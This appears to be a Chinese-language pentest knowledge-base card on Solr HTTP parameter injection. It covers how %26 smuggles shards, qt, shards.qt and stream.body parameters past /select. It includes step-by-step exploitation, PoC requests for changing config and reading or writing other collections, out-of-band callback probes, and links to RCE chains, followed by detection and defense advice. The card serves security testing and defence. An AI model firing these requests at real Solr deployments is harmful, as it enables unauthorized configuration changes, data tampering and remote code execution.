---
id: web-java-component-solr-http-parameter-injection-shards-qt-config-update
title: Solr HTTP 参数注入：应用未对拼进 Solr 查询 URL 的用户输入再编码，用 %26 注入 shards/qt/shards.qt/stream.body 等参数 → 越过 /select 打 Config/Update、跨集合读写与数据修改
type: scenario
domain: web
path: web/java/component
technique: solr-http-parameter-injection-shards-qt-stream-body
tags:
- solr
- java
- parameter-injection
- http-parameter-injection
- ssrf
- shards
- rce
- cross-collection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:50:30+08:00'
  notes: 已对照 content.md 与 8 张图核对：Java 示例代码(/select?q=+q+&fl=...)、%26 注入增参、shards/qt/shards.qt/stream.body 四个参数、改配置/跨集合读写示例请求、黑盒 OOB 两行 payload 均与原文一致；图01 为 Solr 6.6.2 Admin 界面、图02/03 为 select 请求响应。未本机复现。
url: /docs/web/java/component/web-java-component-solr-http-parameter-injection-shards-qt-config-update/
draft: false
kb_aliases:
- Solr 参数注入
- Solr parameter injection
- solr-injection
- shards 参数注入
- qt=/update 注入
- shards.qt=/update
- stream.body 参数注入
---

## 一句话结论

Web 应用若把用户输入直接拼进发往 Solr REST API 的 URL（`"/select?q=" + q + "&fl=..."`，不 URL 编码），解码后的输入会被当作 Solr 查询串的**分隔符** `&`：传 `q=Apple%26xxx=yyy` 就会把 `xxx=yyy` 作为额外参数送给 Solr。用 `shards`、`qt=/update`、`shards.qt=/update`、`stream.body` 等参数就能脱离 `/select`，让目标 Solr 变成访问自身 Config/Update API 的跳板，跨集合读/写数据、改配置，进而接 RCE 链。

## 原理

- **注入点**：后端拼 URL 的典型代码 `String query = "/select?q=" + q + "&fl=id,name&rows=10"; http.get(solrBase + query)`。用户输入 `%26` 被应用解码成 `&` 后，转发给 Solr 时没有再次 URL 编码，于是被 Solr 当作参数分隔符。
- 正常请求 `GET /search?q=Apple` → 应用请求 `GET /solr/db/select?q=Apple`；恶意请求 `GET /search?q=Apple%26xxx=yyy` → 应用请求 `GET /solr/db/select?q=Apple&xxx=yyy`。
- **可走私的有用 Solr 参数**：
  - `shards=<url>`：指定分片地址，Solr 会向这个地址发请求——让它指向 `127.0.0.1` 的 Solr 本身，即可成为反向代理式的自我请求通道，去访问/控制 `config`、`update` 等原本不在业务/网络边界内的端点（甚至 Admin API）；
  - `qt=/update`：重写请求处理的 endpoint（原本是 `/select`），让同样请求走到 `/update`；
  - `shards.qt=/update`：另一种 endpoint 重写；
  - `stream.body=xxx`：重写整个请求（新版本禁用，仅旧版本可用）。
- **后果**：可修改 Solr 配置属性、跨集合查询/写入任意 collection 的数据，组合 Config API 等还可 RCE。

## 触发条件

- 有一个 Web 应用搜索入口，参数被解码后原样拼进 Solr 查询 URL（未再 URL 编码）。
- Solr 实例（通常 8983）可达（应用→Solr 或直接）；未开启鉴权或凭据可得。
- 目标 Solr 版本支持 `shards`/`qt`/`stream.body` 这些参数（`stream.body` 新版本禁用）。
- 业务仅暴露 `/select` 也没关系（通过参数注入改写端点）。

## 利用步骤

1. 找到把搜索词传给 Solr 的应用入口（`/search?q=...` 等），用 `q=XXX%26yyy=zzz` 测试：看响应/回显的 `responseHeader.params` 是否多出参数。
2. 黑盒 OOB 确认：让 `q` 里注入 `shards=http://callback_server/solr`，看 callback 是否收到目标 Solr 的请求：
   `GET /xxx?q=aaa%26shards=http://callback_server/solr`
   `GET /xxx?q=aaa%26shards=http://callback_server/solr`（或直接 `?q=aaa&shards=...` 视入口而定）。
3. 注入 `shards=http://127.0.0.1:8983/solr/<collection>/config%23` + `stream.body={"set-property":{...}}` 改配置；或用 `qt=/update`+`stream.body=[...]` 写数据。
4. 用 `shards=http://127.0.0.1:8983/solr/atom&qt=/select?fl=id,name:author&wt=json` 之类切换端点/集合读取其他仓库数据。
5. 组合漏洞链（CVE-2017-12629 RunExecutableListener、CVE-2019-0192 jmx.serviceUrl 等）拿 RCE。

## PoC

```text
# 正常 → 恶意（应用的 /search?q= 入口，转发时未逃逸）
GET /search?q=Apple%26xxx=yyy
# 应用 → Solr： GET /solr/db/select?q=Apple&xxx=yyy  （注入成功）

# 改 Solr 配置属性
GET /search?q=Apple&shards=http://127.0.0.1:8983/solr/collection/config%23&stream.body={"set-property":{"xxx":"yyy"}}

# 写/改指定仓库数据（经 shards + qt=/update + stream.body）
GET /solr/db/select?q=Apple&shards=http://127.0.0.1:8983/solr/atom&qt=/update?stream.body=[%257b%2522id%2522:%25221338%2522,%2522author%2522:%2522orange%2522%257d]%26wt=json&commit=true&wt=json

# 读其他仓库数据
GET /solr/db/select?q=orange&shards=http://127.0.0.1:8983/solr/atom&qt=/select?fl=id,name:author&wt=json
```

```text
# 黑盒 OOB 检测（$q 会拼进 Solr 请求时）
GET /xxx?q=aaa%26shards=http://callback_server/solr
GET /xxx?q=aaa&shards=http://callback_server/solr
```

原文在本地 Solr 6.6.2（示例数据）验证；未在本机复现。

## 变体与关联

- 本地参数注入（q 已被 URL 编码时的另一条注入路径）：[[web-java-component-solr-local-params-injection-xmlparser-join-parser]]。
- 被参数注入调入的后续链（库内已有卡）：[[web-java-component-solr-cve-2017-12629-xxe-runexecutablelistener-rce]]（Config API add-listener→RunExecutableListener RCE）、[[web-java-component-solr-cve-2019-0193-dataimport-dataconfig-script-transformer-rce]]（DIH dataConfig）、新卡 [[web-java-component-solr-cve-2019-0192-jmx-serviceurl-jndi-deserialization]]。
- 原文还演示用 `fl=name:[value v='...']`+`[xml]` 注入响应做 XSS：[[web-java-component-solr-response-xss-fl-value-xml-transformer]]。
- 读文件/SSRF 类：[[web-java-component-solr-cve-2017-3163-replication-filecontent-path-traversal]]、[[web-java-component-solr-cve-2017-3164-replication-fetchindex-masterurl-ssrf]]。

## 检测与防御

- 服务端对拼进 Solr URL 的每一段参数做 URL 编码（`URLEncoder.encode`）；不要在解码后再拼接。
- Solr 9983/8983 仅对受信应用开放；启用 Solr 鉴权并限制可用的 handler（禁用 stream.body 等 Dynamic/Config API 经 `/select` 可达）。
- 监控 Solr 请求中出现 `shards=` 指向 localhost/外部、`qt=/update`、`stream.body`、`shards.qt` 等可疑参数。
- 排查代码里字符串拼 URL 调 Solr 的地方（特别是把 `q`、过滤器等参数直接拼接的）。
